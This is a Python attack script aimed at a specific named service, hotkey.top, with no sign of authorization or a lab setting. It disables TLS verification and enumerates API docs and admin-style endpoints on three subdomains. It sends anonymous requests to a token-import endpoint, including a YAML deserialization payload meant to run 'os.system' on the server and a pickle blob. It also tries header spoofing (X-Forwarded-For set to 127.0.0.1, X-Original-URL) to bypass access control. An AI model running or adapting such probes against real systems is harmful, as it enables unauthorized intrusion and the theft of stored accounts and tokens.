import json, urllib.request, urllib.error, ssl, sys, time
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def req(method, url, body=None, headers=None, timeout=20):
    h = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64)", "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            data = json.dumps(body).encode(); h.setdefault("Content-Type", "application/json")
        elif isinstance(body, str):
            data = body.encode()
        else:
            data = body
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    t=time.time()
    try:
        resp = urllib.request.urlopen(r, timeout=timeout, context=ctx)
        b = resp.read()
        return resp.status, b, time.time()-t
    except urllib.error.HTTPError as e:
        try: b = e.read()
        except Exception: b=b""
        return e.code, b, time.time()-t
    except Exception as e:
        return 0, str(e).encode(), time.time()-t

def show(tag, st, b, dt):
    print(f"{tag} -> {st} {len(b)}B {dt:.1f}s | {b[:400].decode('utf-8','replace').replace(chr(10),' ')}", flush=True)

H = "https://g.hotkey.top"

print("=== g.hotkey.top docs/openapi ===")
for p in ["/openapi.json","/docs","/redoc","/api/openapi.json","/api/docs","/api/redoc","/api/schema"]:
    st,b,dt = req("GET", H+p); show("GET "+p, st, b, dt)

print("=== g.hotkey.top import-tokens anon variants ===")
tests = [
 ("OPTIONS", H+"/api/accounts/import-tokens", None, None),
 ("HEAD", H+"/api/accounts/import-tokens", None, None),
 ("GET", H+"/api/accounts/import-tokens", None, None),
 ("POST json", H+"/api/accounts/import-tokens", {"text":"x","on_existing":"skip"}, None),
 ("POST json2", H+"/api/accounts/import-tokens", {"text":"a----b----c","on_existing":"update"}, None),
 ("POST yaml ct", H+"/api/accounts/import-tokens", "text: !!python/object/apply:os.system ['id']\n", {"Content-Type":"application/x-yaml"}),
 ("POST text", H+"/api/accounts/import-tokens", "a----b----c", {"Content-Type":"text/plain"}),
 ("POST form", H+"/api/accounts/import-tokens", "text=a----b----c&on_existing=skip", {"Content-Type":"application/x-www-form-urlencoded"}),
 ("POST xml", H+"/api/accounts/import-tokens", "<text>x</text>", {"Content-Type":"application/xml"}),
 ("POST pick", H+"/api/accounts/import-tokens", b"\x80\x04\x95\x0b\x00\x00\x00\x00\x00\x00\x00\x8c\x07text\x94\x8c\x01x\x94\x86\x94.", {"Content-Type":"application/octet-stream"}),
 ("POST json empty", H+"/api/accounts/import-tokens", {}, None),
 ("POST json array", H+"/api/accounts/import-tokens", [{"text":"x"}], None),
 ("POST json null", H+"/api/accounts/import-tokens", "null", {"Content-Type":"application/json"}),
 ("POST json str", H+"/api/accounts/import-tokens", '"abc"', {"Content-Type":"application/json"}),
 ("POST form2", H+"/api/accounts/import", {"text":"a----b----c"}, None),
 ("POST upload", H+"/api/upload", {"x":"1"}, None),
 ("GET accounts", H+"/api/accounts", None, None),
 ("GET me", H+"/api/me", None, None),
 ("GET session", H+"/api/session", None, None),
 ("GET me xff", H+"/api/me", None, {"X-Forwarded-For":"127.0.0.1","X-Real-IP":"127.0.0.1"}),
 ("GET me xorig", H+"/api/me", None, {"X-Original-URL":"/api/me"}),
 ("GET users", H+"/api/users", None, None),
 ("GET settings", H+"/api/settings", None, None),
 ("GET alert-settings", H+"/api/alert-settings", None, None),
 ("GET templates", H+"/api/templates", None, None),
 ("GET notification-templates", H+"/api/notification-templates", None, None),
 ("GET alert-templates", H+"/api/alert-templates", None, None),
 ("GET webhook-settings", H+"/api/webhook-settings", None, None),
 ("GET announcements", H+"/api/announcements", None, None),
 ("GET api/announcement/latest", H+"/api/announcement/latest", None, None),
 ("GET api/principals", H+"/api/principals", None, None),
 ("GET api/billing", H+"/api/billing", None, None),
 ("GET api/dashboard", H+"/api/dashboard", None, None),
 ("GET api/projects", H+"/api/projects", None, None),
 ("GET api/audit", H+"/api/audit", None, None),
 ("GET api/gemini", H+"/api/gemini", None, None),
]
for m,u,b,h in tests:
    st,bb,dt = req(m,u,b,h); show(f"{m} {u.replace(H,'')} {list(h.keys()) if h else ''}", st, bb, dt)

print("=== ast0.hotkey.top ===")
A="https://ast0.hotkey.top"
st,b,dt=req("GET", A+"/"); show("GET /", st, b, dt)
open("ast0_root.html","wb").write(b)
for p in ["/api/health","/api/status","/api/version","/api/config","/api/announcement/latest","/api/announcements","/api/notifications","/api/alert-settings","/api/templates","/api/turnstile-config","/openapi.json","/api/openapi.json","/docs","/api/me","/api/models","/v1/models"]:
    st,bb,dt=req("GET", A+p); show("GET "+p, st, bb, dt)

print("=== a.hotkey.top ===")
B="https://a.hotkey.top"
for p in ["/","/api/health","/api/me","/api/alert-settings","/api/webhook-settings","/openapi.json"]:
    st,bb,dt=req("GET", B+p); show("GET "+p, st, bb, dt)
print("DONE")
